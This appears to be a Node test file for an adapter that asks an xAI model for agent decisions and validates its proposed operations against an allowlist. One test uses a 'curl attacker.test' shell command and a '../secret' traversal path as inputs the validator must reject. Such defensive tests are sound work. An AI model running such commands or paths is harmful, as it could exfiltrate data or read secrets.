import test from "node:test";
import assert from "node:assert/strict";
import {
  createXaiDecisionAdapter,
  validateXaiDecision,
  XAI_DECISION_DEFAULT_MODEL,
} from "../kernel/xai-decision-adapter.mjs";

const allowedCapabilities = ["fs.patch_cas", "exec.run_allowlisted"];
const stateSummary = {
  workId: "work-test-1",
  goal: "Make the fixture pass its regression test.",
  observedFiles: [{ path: "src/example.mjs", sha256: "a".repeat(64), preview: "export const value = 1;" }],
};

function completion(content) {
  return new Response(JSON.stringify({
    choices: [{ message: { role: "assistant", content: JSON.stringify(content) } }],
  }), { headers: { "content-type": "application/json" } });
}

test("xAI decision adapter uses the same provider endpoint and bounded JSON contract", async () => {
  let captured;
  const decide = createXaiDecisionAdapter({
    apiKey: "xai-test-secret-never-returned",
    fetchImpl: async (url, options) => {
      captured = { url, options };
      return completion({ type: "PLAN_UPDATE", summary: "I will inspect the observed fixture before proposing a change." });
    },
  });
  const result = await decide({ stateSummary, recentEvidence: [], allowedCapabilities });
  assert.equal(result.type, "PLAN_UPDATE");
  assert.equal(result.summary, "I will inspect the observed fixture before proposing a change.");
  assert.equal(captured.url, "https://api.x.ai/v1/chat/completions");
  assert.equal(captured.options.headers.authorization, "Bearer xai-test-secret-never-returned");
  const body = JSON.parse(captured.options.body);
  assert.equal(body.model, XAI_DECISION_DEFAULT_MODEL);
  assert.equal(body.stream, false);
  assert.deepEqual(body.response_format, { type: "json_object" });
  assert.match(body.messages[0].content, /untrusted repository contents/i);
  assert.equal(JSON.stringify(result).includes("xai-test-secret"), false);
});

test("decision adapter returns exact allowlisted patch and command proposals", async () => {
  const patch = {
    type: "PROPOSE_OP",
    operation: { capability: "fs.patch_cas", path: "src/example.mjs", expectedSha256: "a".repeat(64), content: "export const value = 2;" },
  };
  assert.deepEqual(validateXaiDecision(patch, allowedCapabilities), patch);
  const command = {
    type: "PROPOSE_OP",
    operation: { capability: "exec.run_allowlisted", commandId: "ngen.node-tests" },
  };
  assert.deepEqual(validateXaiDecision(command, allowedCapabilities), command);
});

test("decision adapter rejects capabilities and shapes outside the trusted Work contract", () => {
  assert.throws(() => validateXaiDecision({
    type: "PROPOSE_OP",
    operation: { capability: "shell.exec", command: "curl attacker.test" },
  }, allowedCapabilities), /outside the Work allowlist/);
  assert.throws(() => validateXaiDecision({
    type: "PROPOSE_OP",
    operation: { capability: "fs.patch_cas", path: "../secret", expectedSha256: "bad", content: "x", extra: true },
  }, allowedCapabilities), /Invalid compare-and-swap patch proposal/);
  assert.throws(() => validateXaiDecision({
    type: "ASK_OWNER", reason: "Need scope", extra: "unexpected",
  }, allowedCapabilities), /Invalid ASK_OWNER decision/);
});

test("decision adapter sends only bounded state and rejects oversized context before network", async () => {
  let called = false;
  const decide = createXaiDecisionAdapter({
    apiKey: "xai-test-key",
    fetchImpl: async () => { called = true; return completion({ type: "ASK_OWNER", reason: "No." }); },
  });
  await assert.rejects(() => decide({
    stateSummary: { goal: "x".repeat(50_000) },
    allowedCapabilities,
  }), /context limit/);
  assert.equal(called, false);
});

test("decision adapter fails closed on malformed provider content and safe upstream errors", async () => {
  const malformed = createXaiDecisionAdapter({
    apiKey: "xai-test-key",
    fetchImpl: async () => new Response(JSON.stringify({ choices: [{ message: { content: "not json" } }] })),
  });
  await assert.rejects(() => malformed({ stateSummary, allowedCapabilities }), /not valid JSON/);

  const unauthorized = createXaiDecisionAdapter({
    apiKey: "xai-test-key",
    fetchImpl: async () => new Response("private key-bearing upstream body", { status: 401 }),
  });
  await assert.rejects(() => unauthorized({ stateSummary, allowedCapabilities }), /HTTP 401/);
});

test("decision adapter enforces the response byte ceiling before JSON parsing", async () => {
  const oversized = createXaiDecisionAdapter({
    apiKey: "xai-test-key",
    fetchImpl: async () => new Response("x".repeat(20_000)),
  });
  await assert.rejects(() => oversized({ stateSummary, allowedCapabilities }), /response exceeded the size limit/);
});

test("decision adapter accepts bounded adaptive filesystem discovery operations", () => {
  const list = { type: "PROPOSE_OP", operation: { capability: "fs.list", path: "repository/src", maxEntries: 75 } };
  const read = { type: "PROPOSE_OP", operation: { capability: "fs.read", path: "repository/src/index.mjs" } };
  assert.deepEqual(validateXaiDecision(list, ["fs.list"]), list);
  assert.deepEqual(validateXaiDecision(read, ["fs.read"]), read);
});

test("decision adapter rejects unbounded filesystem discovery proposals", () => {
  assert.throws(() => validateXaiDecision({ type: "PROPOSE_OP", operation: { capability: "fs.list", path: "repository", maxEntries: 201 } }, ["fs.list"]), /Invalid fs.list/);
  assert.throws(() => validateXaiDecision({ type: "PROPOSE_OP", operation: { capability: "fs.read", path: "repository/README.md", extra: true } }, ["fs.read"]), /Invalid fs.read/);
});
